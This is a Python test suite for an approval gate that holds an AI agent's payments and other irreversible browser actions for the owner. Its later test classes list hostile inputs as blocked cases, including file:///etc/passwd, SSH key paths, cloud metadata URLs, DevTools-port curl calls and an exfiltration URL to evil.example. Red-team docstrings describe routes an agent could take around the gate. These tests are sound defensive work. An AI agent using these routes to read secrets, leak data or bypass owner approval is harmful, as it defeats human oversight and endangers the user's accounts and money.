            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT, 'pw': True}, b, said=bg.asked(self.s, self.tid))['hold'])   # ...an account's form
        self.assertIn('submit them all yourself', b.seen[0])

    def test_a_reversible_act_sure_of_it_passes(self):
        with verdict({'irreversible': False, 'sure': True, 'what': 'opens the order summary'}):
            self.assertFalse(one(self.s, self.act, {'url': CHECKOUT}, Brain(None))['hold'])


class Holding(unittest.TestCase):
    def setUp(self):
        # The checkout fixture has a readable page with no filled fields.
        form = mock.patch('taskuary.signin.form_state', return_value={'fields': []})
        form.start()
        self.addCleanup(form.stop)
        self.s = MemoryStore(); self.tid = Factory(self.s).task('Pay the toll invoice')
        self.told = []
        self.sess = SimpleNamespace(sid='run1', send_prompt=lambda text, as_owner=True: self.told.append(turn_told(self.s, self.tid, text)))

    def held(self, cmd='agent-browser click @e12', v=None):
        with on(), verdict(v or {'irreversible': True, 'sure': True, 'what': 'pays the $412.50 order on toll.example'}):
            return bg.check(self.s, self.tid, 'run1', cmd, Brain(None))

    def heard(self):
        "What the agent was told - on its own thread now, since a chat's send_prompt is its whole next turn (browsergate._tell)."
        return until(lambda: self.told, 5)

    def pending(self): return self.s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (self.tid,))

    def test_a_payment_is_one_card_with_its_amount_and_payee_and_his_press_pays_once(self):
        """The owner, 2026-12-11: "paying is a card he presses". It was refused to the agent with the page to hand him - no card, no road. Now it
        is one action card showing the amount, currency and payee; nothing is paid until his press; his press pays exactly that, once."""
        pay = {'big': True, 'kind': 'money', 'sure': True, 'irreversible': True, 'what': 'Pay the toll invoice on toll.example',
               'amount': '412.50', 'currency': 'USD', 'payee': 'Payworth'}
        d = self.held(v=pay)['hookSpecificOutput']
        self.assertEqual(d['permissionDecision'], 'deny'); self.assertIn('held this for the owner', d['permissionDecisionReason'])
        [rv] = self.pending()
        p = json.loads(rv['DraftText'])
        self.assertEqual(p['pays'], {'amount': '412.50', 'currency': 'USD', 'payee': 'Payworth'})
        self.assertIn('412.50 USD to Payworth', rv['Reason'])
        ran = []
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': CHECKOUT}), \
                mock.patch('taskuary.workerstate._live', return_value=self.sess), \
                mock.patch.object(bg, '_run', lambda sid, args, wait, tag: (0, SNAP) if args[0] == 'snapshot' else ran.append((sid, args)) or (0, '✓ Done')):
            self.assertTrue(verdicts.decide(self.s, rv, 'approve')['ok'])
            verdicts.decide(self.s, self.s.get_review(rv['ReviewId']), 'approve')
        self.assertEqual(ran, [('run1', ['click', '@e12'])], 'paid once: a second press does nothing')
        # ...and his press on one payment is no yes for the next: the same Pay again is a card again
        self.held(v=pay)
        self.assertEqual(len(self.pending()), 1)

    def test_an_irreversible_act_is_refused_and_put_on_the_task(self):
        out = self.held()
        d = out['hookSpecificOutput']
        self.assertEqual((d['hookEventName'], d['permissionDecision']), ('PreToolUse', 'deny'))
        self.assertIn('held this for the owner', d['permissionDecisionReason'])
        [rv] = self.pending()
        p = json.loads(rv['DraftText'])
        self.assertEqual((p['action'], p['sid'], p['args'], p['url'], p['site']), ('browser_act', 'run1', ['click', '@e12'], CHECKOUT, 'toll.example'))
        self.assertIn('pays the $412.50 order on toll.example', rv['Reason'])
        self.held()                                                                   # tried again: the same card, not a second
        self.assertEqual(len(self.pending()), 1)
        # ...but the same ref on ANOTHER page is another act: it was folded into the first card - the agent told its "closes the account"
        # waited on a card that said "pays $412.50", on a page the browser had left, and it never reached the owner
        with on('https://pay.toll.example/account/close', '- button "Close my account" [ref=e12]'), \
                verdict({'irreversible': True, 'sure': True, 'what': 'closes the account on toll.example'}):
            bg.check(self.s, self.tid, 'run1', 'agent-browser click @e12', Brain(None))
        self.assertEqual([json.loads(r['DraftText'])['what'] for r in self.pending()],
                         ['pays the $412.50 order on toll.example', 'closes the account on toll.example'])

    def test_his_yes_to_a_press_on_a_site_stands_for_the_task_and_his_no_is_told_and_a_new_ask_is_a_new_card(self):
        # ONE RULE (gate.decide, 2026-11-19): the same press on the same site he approved on this task runs; his no is told, and the same press
        # asked again is a new card he may dismiss again
        self.held()
        [rv] = self.pending(); p = json.loads(rv['DraftText'])
        self.assertEqual(p['keys'], ['browser|["toll.example", ["click", "@e12"], []]'])       # ...the exact act (security round 7, R7-01)
        with mock.patch.object(bg, '_perform', return_value={'performed': 'done'}): bg.perform(self.s, self.tid, p)
        self.s.decide_review(rv['ReviewId'], 'approved', None, 'owner', 'approved')
        self.assertEqual(self.held(), {})                                              # runs: no second card
        self.assertEqual(self.pending(), [])
        s2 = MemoryStore(); t2 = Factory(s2).task('Pay the toll invoice')
        self.s, self.tid = s2, t2
        self.held(); [rv] = self.pending(); p = json.loads(rv['DraftText'])
        with mock.patch.object(bg, '_tell'): bg.declined(self.s, self.tid, p)
        self.s.decide_review(rv['ReviewId'], 'rejected', None, 'owner', 'dismissed')
        self.assertNotIn('dismissed', self.held()['hookSpecificOutput']['permissionDecisionReason'])
        self.assertEqual(len(self.pending()), 1)

    def test_a_line_of_acts_is_one_ask_not_one_per_act(self):
        # 2026-11-17: a sign-up's four fills and ticks were four model calls in a row, each with the same page, before the hook could answer
        calls, ok = [], {'irreversible': False, 'sure': True, 'what': 'fills the form'}
        with on(), answers(ok, ok, ok, ok, calls=calls):
            out = bg.check(self.s, self.tid, 'run1', 'agent-browser fill @e1 "a" && agent-browser fill @e2 "b" && agent-browser check @e3 && '
                                                     'agent-browser click @e4', Brain(None))
        self.assertEqual((out, len(calls)), ({}, 1))

    def test_his_words_pass_each_act_on_its_own_and_never_a_payment(self):
        said = 'Sign up for DealFlow and buy the Pro plan.'
        todo = bg.acts('agent-browser fill @e1 "a" && agent-browser click @e12')
        with answers({'irreversible': True, 'sure': True, 'what': 'pays $49', 'asked': True, 'big': True}):      # ...the fill is a fact, never asked
            self.assertEqual([v['hold'] for v in bg.judge(self.s, todo, {'url': CHECKOUT}, Brain(None), said=said)], [False, True])

    def test_a_payment_in_a_line_that_also_pushes_is_held_where_it_runs(self):
        """A line that clicks Pay and pushes (`click @e12 && git push`): the shell's gate judges the push, and the click is held where it
        runs (gate) - never waved through with the push's card, a trusted repo or the terminal's own prompt."""
        pay = {'irreversible': True, 'sure': True, 'what': 'pays the $412.50 order on toll.example', 'big': True}
        with on(), verdict(pay), mock.patch('taskuary.shellgate.trusted', return_value='northwind/ledger'):
            self.assertEqual(_check(self.s, self.tid, 'run1', 'agent-browser click @e12 && git push origin main', 'Bash', r'C:\work\ledger'), {})
            self.assertIn(bg.HELD, gate.judge(self.s, self.tid, 'run1', 'agent-browser click @e12', r'C:\work\ledger'))
        [rv] = self.pending(); p = json.loads(rv['DraftText'])
        self.assertEqual((p['action'], p['args']), ('browser_act', ['click', '@e12']))

    def test_a_reversible_act_runs_and_nothing_is_queued(self):
        self.assertEqual(self.held('agent-browser fill @e1 "Northwind"', {'irreversible': False, 'sure': True, 'what': 'types a name'}), {})
        self.assertEqual(self.pending(), [])

    def test_an_agent_cannot_propose_one_itself(self):
        self.assertEqual(proposals.parse('TASKUARY-PROPOSE {"action": "browser_act", "sid": "run1", "args": ["click", "@e12"]}'), [])

    def test_approve_runs_that_command_on_that_page_and_tells_the_agent(self):
        self.held(); [rv] = self.pending()
        ran = []
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': CHECKOUT + '#top'}), \
                mock.patch('taskuary.workerstate._live', return_value=self.sess), \
                mock.patch.object(bg, '_run', lambda sid, args, wait, tag: (0, SNAP) if args[0] == 'snapshot' else ran.append((sid, args)) or (0, '✓ Done')):
            out = verdicts.decide(self.s, rv, 'approve')
        self.assertTrue(out['ok'], out)
        self.assertEqual(ran, [('run1', ['click', '@e12'])])
        self.assertIn('The owner approved it', self.heard()[0]); self.assertIn('agent-browser click @e12', self.told[0])
        self.assertEqual(self.pending(), [])

    def test_his_yes_runs_only_on_the_tab_it_was_held_on_while_that_tab_is_on_its_page(self):
        """Walk 5, 2026-11-19: a sign-up held on one site's tab stayed lit while another site's tab was shown, and his Approve ran on that other
        site's page. A held step names its tab; Approve runs there only (switched to it if another is shown), and refuses where that tab left
        its page - in plain words, the card over, the agent told."""
        with mock.patch.object(browserview, 'active_tab', return_value='T1'),                 mock.patch.object(browserview, 'pages', return_value=[{'id': 'T1', 'url': CHECKOUT, 'type': 'page'}]):
            self.held()
        [rv] = self.pending(); p = json.loads(rv['DraftText'])
        self.assertEqual((p['tab'], p['url']), ('T1', CHECKOUT))
        other = {'id': 'T2', 'url': 'http://127.0.0.12:8080/quota', 'type': 'page'}
        switched = []
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': other['url']}),                 mock.patch.object(browserview, 'pages', return_value=[{'id': 'T1', 'url': CHECKOUT, 'type': 'page'}, other]),                 mock.patch.object(browserview, 'active_tab', side_effect=lambda sid: switched[-1] if switched else 'T2'),                 mock.patch.object(browserview, 'switch_tab', side_effect=lambda sid, t: switched.append(t) or True),                 mock.patch.object(bg, 'page', return_value={'url': CHECKOUT, 'open': True, 'elements': SNAP}),                 mock.patch.object(bg, '_run', return_value=(0, 'done')) as run, mock.patch('taskuary.workerstate._live', return_value=self.sess):
            out = verdicts.decide(self.s, rv, 'approve')
        self.assertTrue(out['ok'], out); self.assertEqual(switched, ['T1']); self.assertEqual([c.args[1] for c in run.call_args_list if c.args[3] == 'act'], [['click', '@e12']])     # on its own tab, never the one shown (then its page read for its agent)
        # ...and where its tab has left its page: nothing runs, said plainly
        self.tid = Factory(self.s).task('Pay the parking invoice')
        with mock.patch.object(browserview, 'active_tab', return_value='T1'),                 mock.patch.object(browserview, 'pages', return_value=[{'id': 'T1', 'url': CHECKOUT, 'type': 'page'}]):
            self.held()
        [rv] = self.pending()
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': other['url']}),                 mock.patch.object(browserview, 'pages', return_value=[{'id': 'T1', 'url': other['url'], 'type': 'page'}]),                 mock.patch.object(bg, '_run') as run, mock.patch('taskuary.workerstate._live', return_value=self.sess):
            out = verdicts.decide(self.s, rv, 'approve')
        self.assertFalse(out['ok']); run.assert_not_called()
        self.assertIn('already left that page', out['send_error']); self.assertIn('holds it again', out['send_error'])

    def test_a_held_upload_runs_in_the_agents_folder_on_approve(self):
        """`upload @e5 ./resume.pdf` held and approved ran from the SERVER's folder: the relative path named another file, or none, and a held
        `download @e5 ./invoice.pdf` saved where nobody looks. The held command runs where the agent ran it, as a held shell step does."""
        work = r'C:\work\offsite'
        with on(snap='- button "Attach your resume" [ref=e5]'), verdict({'irreversible': True, 'sure': True, 'what': 'uploads resume.pdf to jobs.example'}):
            gate.judge(self.s, self.tid, 'run1', 'agent-browser upload @e5 ./resume.pdf', work)
        [rv] = self.pending(); self.assertEqual(json.loads(rv['DraftText'])['cwd'], work)
        ran = []
        def run(sid, args, wait, tag, cwd=None):
            ran.append((args, cwd)); return (0, '- button "Attach your resume" [ref=e5]') if args[0] == 'snapshot' else (0, '✓ Done')
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': CHECKOUT}), mock.patch.object(bg, '_run', run), \
                mock.patch('taskuary.workerstate._live', return_value=self.sess):
            self.assertTrue(verdicts.decide(self.s, rv, 'approve')['ok'])
        self.assertIn((['upload', '@e5', './resume.pdf'], work), ran)

    def test_a_hold_that_fails_to_be_filed_still_holds(self):
        """A payment judged irreversible whose card failed to be written - a busy store, a record that raised - ran with no card and no
        press. Once there is an act, a failure is a hold."""
        with on(), verdict({'irreversible': True, 'sure': True, 'what': 'pays the $412.50 order on toll.example'}), \
                mock.patch('taskuary.proposals.queue', side_effect=RuntimeError('database is locked')):
            self.assertIn('nothing was done', gate.judge(self.s, self.tid, 'run1', 'agent-browser click @e12'))

    def test_a_ref_that_names_another_control_by_the_press_is_not_acted_on(self):
        """A checkout on one address re-draws itself: held as @e12 "Continue", by the owner's Approve a fresh snapshot gave @e12 to "Remove
        item" - the address was the same, so the click ran on a control nobody approved. The ref must still name what was held."""
        self.held(); [rv] = self.pending()
        self.assertEqual(json.loads(rv['DraftText'])['control'], {'name': 'Continue', 'role': 'button'})
        moved = SNAP.replace('button "Continue" [ref=e12]', 'button "Remove item" [ref=e12]')
        ran = []
        def run(sid, args, wait, tag):
            ran.append(args)
            return (0, moved) if args[0] == 'snapshot' else (0, '✓ Done')
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': CHECKOUT}), mock.patch.object(bg, '_run', run):
            out = verdicts.decide(self.s, rv, 'approve')
        self.assertFalse(out['ok']); self.assertIn('no longer', out['send_error'])
        self.assertNotIn(['click', '@e12'], ran)

    def test_a_restart_between_the_held_submit_and_his_press_opens_its_page_again_and_presses_exactly_what_the_card_showed(self):
        """Walk 33 (locked rule 7): a restart shut the browser under a held "Submit" with the form filled; his Approve answered "the agent's
        browser is closed - nothing was done" and the agent filled it again for a second card. His one press opens the page again, fills back
        what the card shows, and presses the control it was held on - by the ref the new page gives it; where the page cannot be put back as
        shown, nothing is pressed."""
        filled = [{'k': 'terms', 't': 'select-one', 'f': 0, 'v': 'Net 45'}]
        with mock.patch.object(bg, 'page', return_value={'url': CHECKOUT, 'open': True, 'elements': SNAP, 'fields': filled}), \
                verdict({'irreversible': True, 'sure': True, 'what': 'submits the vendor form on toll.example'}):
            bg.check(self.s, self.tid, 'run1', 'agent-browser click @e12', Brain(None))
        [rv] = self.pending()
        again = SNAP.replace('[ref=e12]', '[ref=e31]').replace('[ref=e3]', '[ref=e12]')     # the new page's refs: e12 is another control now
        def go(holds, snap=again, slow=0.0):
            # ...the page opened again is a stand-in that answers `slow` seconds after the browser opens: loading, with none of its controls drawn
            up, ran, typed, at = [], [], [], []
            ready = lambda: bool(at) and time.time() >= at[0] + slow
            js = lambda e: ('complete' if ready() else 'loading') if e == 'document.readyState' else CHECKOUT if e == 'location.href' else None if e == sitepost.WORDS else typed.append((e, ready()))
            page = SimpleNamespace(js=js, close=lambda: None)
            with mock.patch.object(browserview, 'state', side_effect=lambda sid, fresh=False: {'open': bool(up), 'url': CHECKOUT if up else ''}), \
                    mock.patch.object(browserview, 'start', side_effect=lambda sid, url: up.append(url) or at.append(time.time()) or True), \
                    mock.patch.object(browserview, 'pages', side_effect=lambda sid: [{'id': 'N1', 'url': CHECKOUT}] if up else []), \
                    mock.patch.object(browserview, 'active_tab', return_value='N1'), \
                    mock.patch('taskuary.signin.connect', return_value=page), \
                    mock.patch('taskuary.signin.form_state', return_value={'fields': holds}), \
                    mock.patch.object(bg, '_run', lambda sid, args, wait, tag: (0, snap if ready() else '- document') if args[0] == 'snapshot'
                                      else ran.append(args) or (0, '✓ Done')), \
                    mock.patch.object(bg, 'REOPEN_WAIT', 3.0), mock.patch('taskuary.workerstate._live', return_value=self.sess):
                return verdicts.decide(self.s, rv, 'approve'), up, ran, typed
        # ...walk 34: the page answers a second after it is opened, and his one press still presses what the card showed, on the loaded page
        out, up, ran, typed = go(filled, slow=1.2)
        self.assertTrue(out['ok'], out); self.assertEqual(up, [CHECKOUT])
        [(fill, loaded)] = typed; self.assertIn('Net 45', fill); self.assertTrue(loaded, 'its boxes are filled back once the page has loaded')
        self.assertEqual(ran, [['click', '@e31']])            # "Continue", never what e12 names now
        self.assertEqual(self.pending(), [])
        # ...and a page that came back without what the card showed, or without its control: nothing is pressed
        for holds, snap in (([], again), (filled, again.replace('"Continue"', '"Remove item"'))):
            self.tid = Factory(self.s).task('Pay the toll invoice')
            with mock.patch.object(bg, 'page', return_value={'url': CHECKOUT, 'open': True, 'elements': SNAP, 'fields': filled}), \
                    verdict({'irreversible': True, 'sure': True, 'what': 'submits the vendor form on toll.example'}):
                bg.check(self.s, self.tid, 'run1', 'agent-browser click @e12', Brain(None))
            [rv] = self.pending()
            out, _, ran, _ = go(holds, snap)
            self.assertFalse(out['ok']); self.assertEqual(ran, []); self.assertIn('nothing was', out['send_error'])

    def test_dismiss_tells_the_agent_it_was_not_done(self):
        self.held(); [rv] = self.pending()
        with mock.patch('taskuary.workerstate._live', return_value=self.sess), mock.patch.object(bg, '_run') as run:
            self.assertTrue(verdicts.decide(self.s, rv, 'reject')['ok'])
        run.assert_not_called()
        # ...told as his own with the agent's next turn: his no never wakes it (the owner, 2026-11-26)
        from taskuary import events
        self.assertIn('did not approve it', events.take(self.s, self.tid)[0]); self.assertTrue(stays(lambda: self.told == []))


PAY = 'http://127.0.0.1:8765/checkout'
PAY_SNAP = '- heading "Pay for your order" [level=1]\n- textbox "Card name" [ref=e3]\n- button "Pay $42.00" [ref=e12]'


class Page:
    "The DevTools connection, stood in: each look at the page reads the next of `reads` (the last repeats); an exception is a page that cannot be read."
    def __init__(self, *reads): self.reads, self.n = list(reads), 0
    def js(self, expr):
        r = self.reads[min(self.n, len(self.reads) - 1)]; self.n += 1
        if isinstance(r, Exception): raise r
        return r
    def close(self): pass


class HeldInTheChat(unittest.TestCase):
    """A HELD PRESS IS ONE CARD IN THE CHAT, watched or not (the owner, 2026-11-18: "payment should be an approval like everything else").
    It was handed to him inside the embedded page wherever someone watched (2026-11-05): in the vendor walk he had to find ten "press it"
    banners in ten tabs of a small pane, and the app had no button of its own. What stays his on the page is only what only he can do there."""
    def setUp(self):
        from taskuary import workerstate as ws
        self.ws, self.s = ws, MemoryStore(); self.tid = Factory(self.s).task('Pay the course fee')
        self.told = []
        self.sess = SimpleNamespace(sid='run1', alive=True, task_id=self.tid, send_prompt=lambda text, as_owner=True: self.told.append(turn_told(self.s, self.tid, text)))
        self.live = mock.patch.dict('taskuary.terminal.SESSIONS', {'run1': self.sess}, clear=True); self.live.start()
        self.addCleanup(self.live.stop)

    def hand(self, url=PAY):
        with on(url, PAY_SNAP), verdict({'irreversible': True, 'sure': True, 'what': 'pays $42.00 on the course page'}),                 mock.patch.object(bg, 'watch', None), mock.patch.object(bg, '_run', lambda sid, a, w, t: (0, '')):
            return bg.check(self.s, self.tid, 'run1', "agent-browser click '@e12'", Brain(None))

    def pending(self): return self.s._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (self.tid,))

    def test_an_agents_click_on_pay_with_the_owner_watching_is_a_card_never_a_press_on_the_page(self):
        why = self.hand()['hookSpecificOutput']
        self.assertEqual(why['permissionDecision'], 'deny')
        [rv] = self.pending(); p = json.loads(rv['DraftText'])
        self.assertEqual((p['action'], p['args'], p['control']), ('browser_act', ["click", "@e12"], {'name': 'Pay $42.00', 'role': 'button'}))
        self.assertFalse([r for r in self.ws.open_requests(self.ws.events(self.s, self.tid)) if r['RequestId'].startswith(browserview.TURN_PREFIX)],
                         'nothing is handed to him inside the page')
        self.assertTrue(bg.held(self.s, self.tid, "run1"))
        self.hand(); self.assertEqual(len(self.pending()), 1, 'tried again: the same card')

    def test_a_button_gone_from_the_same_address_is_past_too(self):
        here, paid = {'href': PAY, 'title': 'Pay', 'there': True}, {'href': PAY + '#paid', 'title': 'Pay', 'there': False}
        self.assertTrue(bg.past(here, paid)); self.assertFalse(bg.past(here, {**here, 'href': PAY + '#top'}))

    def test_a_captcha_hand_over_is_watched_and_stands_until_his_im_done(self):
        # the owner, 2026-11-05: "if we need the user we should wait for them to do it" - and his step ends on his I'm done alone (locked rule 5;
        # the walk, 2026-12-02: the page moving on closed a step he had not finished)
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': PAY}):
            rid = browserview.your_turn(self.s, self.tid, 'run1', 'tick the "I am not a robot" box', watch=None)
        self.assertTrue(bg.hand(self.s, self.tid, rid).get('at'), 'handed on the page: kept on its step card row')
        self.assertEqual(json.loads(self.ws.events(self.s, self.tid)[-1]['ChoicesJson']), [browserview.TURN_DONE])
        here = {'href': PAY, 'title': 'Check', 'marks': ['f:https://challenge.example/box', 'i:card']}
        gone = {'href': PAY, 'title': 'Check', 'marks': ['i:notes']}                  # same address, the challenge and the box gone
        self.assertFalse(bg.watch(self.s, self.tid, 'run1', rid, conn=Page(here, gone), every=0, until=.3))
        self.assertIsNotNone(next((r for r in self.ws.open_requests(self.ws.events(self.s, self.tid)) if r['RequestId'] == rid), None))

    def test_a_captcha_whose_browser_closed_still_stands_for_him_and_tells_the_agent_nothing_yet(self):
        # ...a closed browser settles nothing (walk 32, locked rule 7: the app's own restart closed it and greyed the step): the step waits,
        # its card offers Open the page, and only his I'm done or Dismiss answers it
        with mock.patch.object(browserview, 'state', return_value={'open': True, 'url': PAY}):
            rid = browserview.your_turn(self.s, self.tid, 'run1', 'tick the check box', watch=None)
        here = {'href': PAY, 'title': 'Check', 'marks': ['i:card']}
        with mock.patch.object(browserview, 'state', return_value={'open': False}):
            bg.watch(self.s, self.tid, 'run1', rid, conn=Page(here, RuntimeError('gone')), every=0)
        self.assertTrue(stays(lambda: not self.told))                     # ...nothing said to the agent: the step still waits on him

    def test_the_agent_is_told_the_step_is_a_card_never_a_screen_to_point_at(self):
        # the owner, 2026-11-10: "please click Save at the bottom of the page in the browser pane" - "i cant see the screen"
        carded = self.hand()['hookSpecificOutput']['permissionDecisionReason']
        for said in (carded, browserview.brief(), browserview.offer()):
            self.assertNotIn('beside', said); self.assertNotIn('WATCHING', said)
        self.assertIn('action card on this task', carded); self.assertNotIn('end your turn', carded.lower())


class AtTheCommand(unittest.TestCase):
    """THE HOLD IS UNDER THE ROAD (the design round, 2026-11-18): on Codex the agent's browser pressed a site's final Post itself - the hold
    lived in Claude's hook. Every task session runs Taskuary's `agent-browser` first (gate), which asks before the real one runs."""
    def setUp(self): self.s = MemoryStore(); self.tid = Factory(self.s).task('Post the portal launch')

    def run_shim(self, *args, said=None):
        "The shim run as a Codex shell runs it: no hook, the server asked over HTTP (stood in by judge on this store), the real program recorded."
        ran, asked = [], []
        class Reply:
            def __init__(self, why): self.why = why
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self, *a): return json.dumps({'why': self.why}).encode()
        self.told = []
        def urlopen(req, timeout=None):
            b = json.loads(req.data)
            # ...after it ran, every browser call says what it did (browsergate.after): asked of nothing, told
            if b.get('after'): self.told.append(b['cmd']); return Reply(bg.after(self.s, self.tid, 'run1', b['cmd'], b.get('rc', 0)))
            asked.append(b['cmd'])
            return Reply(gate.judge(self.s, self.tid, 'run1', b['cmd'], b['cwd']))
        with on(snap='- button "Post" [ref=e7]'), verdict(said or {'irreversible': True, 'sure': True, 'what': 'posts the announcement on x.example'}), \
                mock.patch.object(gate, 'real', return_value='real-agent-browser'), mock.patch('urllib.request.urlopen', urlopen), \
                mock.patch('taskuary.spawn.run', lambda argv, **k: ran.append(argv) or type('Done', (), {'returncode': 0})()), mock.patch.object(browserview, 'on_demand'):
            rc = gate.main(['gatefolder', 'agent-browser', *args])
        return rc, ran, asked

    def test_every_task_session_runs_the_gate_first_whatever_its_ai(self):
        from taskuary import terminal
        env = terminal.session_env('assistant', self.tid, sid='run1')
        first = env['PATH'].split(os.pathsep)[0]
        self.assertEqual(first, gate.folder())
        for n in ('agent-browser', 'agent-browser.cmd', 'agent-desktop', 'agent-desktop.cmd'):
            self.assertIn('taskuary.gate', (Path(first) / n).read_text(encoding='utf-8'), n)



    def test_an_unreachable_taskuary_holds_a_press_and_lets_a_look_go(self):
        with mock.patch('urllib.request.urlopen', side_effect=OSError('connection refused')):
            self.assertIn(bg.NOT_RUN, gate.ask('agent-browser', ['click', '@e7']))
            self.assertEqual(gate.ask('agent-browser', ['open', 'https://x.example']), '')

    def test_an_agent_token_may_ask(self):
        from taskuary import guard
        self.assertEqual(guard.denied('POST', '/api/agent/gate'), '')


class LooksThatAreNot(unittest.TestCase):
    """M4: an address carrying a token is a magic link or a way out, and `get value` reads a password box the vault just filled."""
    def test_an_address_with_a_token_or_a_long_query_is_judged_and_a_plain_one_is_not(self):
        for cmd in ('agent-browser open https://toll.example', 'agent-browser goto https://docs.example/guide/setup?tab=mail',
                    'agent-browser get text @e3'):
            self.assertEqual(bg.acts(cmd), [], cmd)
        for url in ('https://bank.example/approve?t=9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c', 'https://x.example/?d=' + 'a' * 50,
                    'https://x.example/c/eyJhbGciOiJIUzI1NiJ9eyJzdWIiOiIxMjM0NTY3ODkwIn0'):
            self.assertEqual([a['verb'] for a in bg.acts(f'agent-browser open {url}')], ['navigate'], url)
        with on(), verdict({'irreversible': True, 'sure': True, 'what': 'approve a payment'}):
            s = MemoryStore(); t = Factory(s).task()
            out = bg.check(s, t, 's1', 'agent-browser open https://bank.example/approve?t=9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c', brain=Brain({}))
        self.assertEqual(out['hookSpecificOutput']['permissionDecision'], 'deny')

    def test_an_address_that_runs_script_or_a_new_tabs_magic_link_is_judged(self):
        """`open "javascript:document.forms[0].submit()"` sent a form as a look, never judged; and `tab new <address>` opened a magic link
        with no look at its token - only open/goto/navigate were read for one."""
        for cmd in ('agent-browser open "javascript:document.forms[0].submit()"', 'agent-browser goto JavaScript:void(0)',
                    'agent-browser tab new "javascript:document.querySelector(\'#pay\').click()"',
                    'agent-browser tab new https://bank.example/approve?t=9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c',
                    # ...and `read <address>`, which fetches it without the browser: the same link, the same way out for what the agent read
                    'agent-browser read https://bank.example/approve?t=9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c', 'agent-browser read https://x.example/?d=' + 'a' * 50):
            self.assertEqual([a['verb'] for a in bg.acts(cmd)], ['navigate'], cmd)
        for cmd in ('agent-browser tab new https://toll.example', 'agent-browser tab 2', 'agent-browser tab', 'agent-browser open about:blank',
                    'agent-browser read', 'agent-browser read https://docs.example/guide --filter auth'):
            self.assertEqual(bg.acts(cmd), [], cmd)

    def test_get_value_on_a_password_box_or_an_unknown_box_is_refused(self):
        snap = '- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]'
        s = MemoryStore(); t = Factory(s).task()
        with on(snap=snap):
            self.assertEqual(bg.check(s, t, 's1', 'agent-browser get value @e1'), {})
            for ref in ('@e2', '@e9', '"#pw"'):
                no = bg.check(s, t, 's1', f'agent-browser get value {ref}')['hookSpecificOutput']
                self.assertEqual(no['permissionDecision'], 'deny', ref)
                self.assertIn('Go on without its value', no['permissionDecisionReason'])      # ...with the way on, never only the no


    def test_a_script_run_while_a_password_box_holds_one_is_refused(self):
        """`get value` on a password box is refused - and `eval` read the same box: judged only on whether it can be undone, a read passed,
        and the password Taskuary had just typed (a sign-up's, waiting for the owner's press) was the agent's to print."""
        snap = '- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]'
        cmd = 'agent-browser eval "document.querySelector(\'input[type=password]\').value"'
        s = MemoryStore(); t = Factory(s).task()
        with on(snap=snap), verdict({'irreversible': False, 'sure': True, 'what': 'reads the page'}):
            with mock.patch('taskuary.signin.holds_password', return_value=True):
                self.assertEqual(bg.check(s, t, 's1', cmd, brain=Brain({}))['hookSpecificOutput']['permissionDecision'], 'deny')
            with mock.patch('taskuary.signin.holds_password', return_value=False):
                self.assertEqual(bg.check(s, t, 's1', cmd, brain=Brain({})), {}, 'with no password in the page, a script is judged as before')


class WhereTheBrowserNeverGoes(unittest.TestCase):
    """Red team #2, T4: the session's Chrome answers on an unauthenticated DevTools port the agent could learn (`get cdp-url`, its variable)
    and drive Chrome past this gate; and `open file:///etc/passwd`, the cloud's metadata address, Taskuary's own API and a short
    `https://evil.example/?d=<what it read>` all ran unjudged - only a long query was read."""
    def setUp(self):
        self.s = MemoryStore(); self.tid = Factory(self.s).task('Compare the vendors'); getattr(bg, 'VISITED', {}).clear()
        self.cdp = browserview.cdp_port('s1')
        from taskuary import config
        self.app = int(config.load()['server'].get('port') or 7787)

    def no(self, cmd): return bg.check(self.s, self.tid, 's1', cmd)['hookSpecificOutput']['permissionDecisionReason']

    def test_a_file_the_metadata_address_its_own_api_and_devtools_are_never_opened(self):
        for url in ('file:///etc/passwd', 'FILE:///C:/Users/alex/.ssh/id_rsa', 'view-source:file:///etc/hosts', 'http://169.254.169.254/latest/meta-data/',
                    'http://2852039166/', 'http://0xa9fea9fe/', 'http://[::ffff:169.254.169.254]/', 'http://[fe80::1]/', 'http://[fd00:ec2::254]/',
                    'http://metadata.google.internal/computeMetadata/v1/', f'http://127.0.0.1:{self.app}/api/tasks', f'http://localhost:{self.cdp}/json',
                    f'http://0.0.0.0:{self.app}/'):
            for verb in ('open', 'goto', 'tab new', 'read'):
                self.assertIn('is not opened', self.no(f'agent-browser {verb} "{url}"'), (verb, url))
        self.assertIn('is not opened', self.no(f'agent-browser open 127.1:{self.app}/api/tasks'), 'an address with no scheme, as Chrome takes it')
        for cmd in ('agent-browser get cdp-url', f'agent-browser connect {self.cdp}', f'agent-browser --cdp {self.cdp} snapshot', 'agent-browser --cdp=9222 open https://toll.example'):
            self.assertIn('DevTools', self.no(cmd), cmd)
            self.assertEqual(gate.asks('agent-browser', cmd), (True, True), 'the launcher asks, and fails closed with Taskuary unreachable')
        # ...and the shell's own road to the port, on every road a shell line takes
        # ...and the real program run past the launcher on PATH (red team round 4): by a path, a package runner, node, a PATH of its own
        for cmd in (f'curl -s http://127.0.0.1:{self.cdp}/json/version', f'python -c "import websocket; websocket.create_connection(\'ws://localhost:{self.cdp}/devtools/browser\')"',
                    'C:/Users/alex/AppData/Roaming/npm/agent-browser click @e7', r'C:\Users\alex\AppData\Roaming\npm\agent-browser.ps1 click @e7',
                    'npx agent-browser@0.41.2 click @e7', 'node ~/npm/agent-browser/bin/agent-browser.js click @e7', 'agent-browser-win32-x64.exe click @e7',
                    'PATH=/usr/local/bin agent-browser click @e7', 'bash -c "/opt/npm/agent-browser click @e7"'):
            self.assertIn(bg.NOT_RUN, gate.reason(gate.check(self.s, self.tid, 'run1', cmd, '')), cmd)
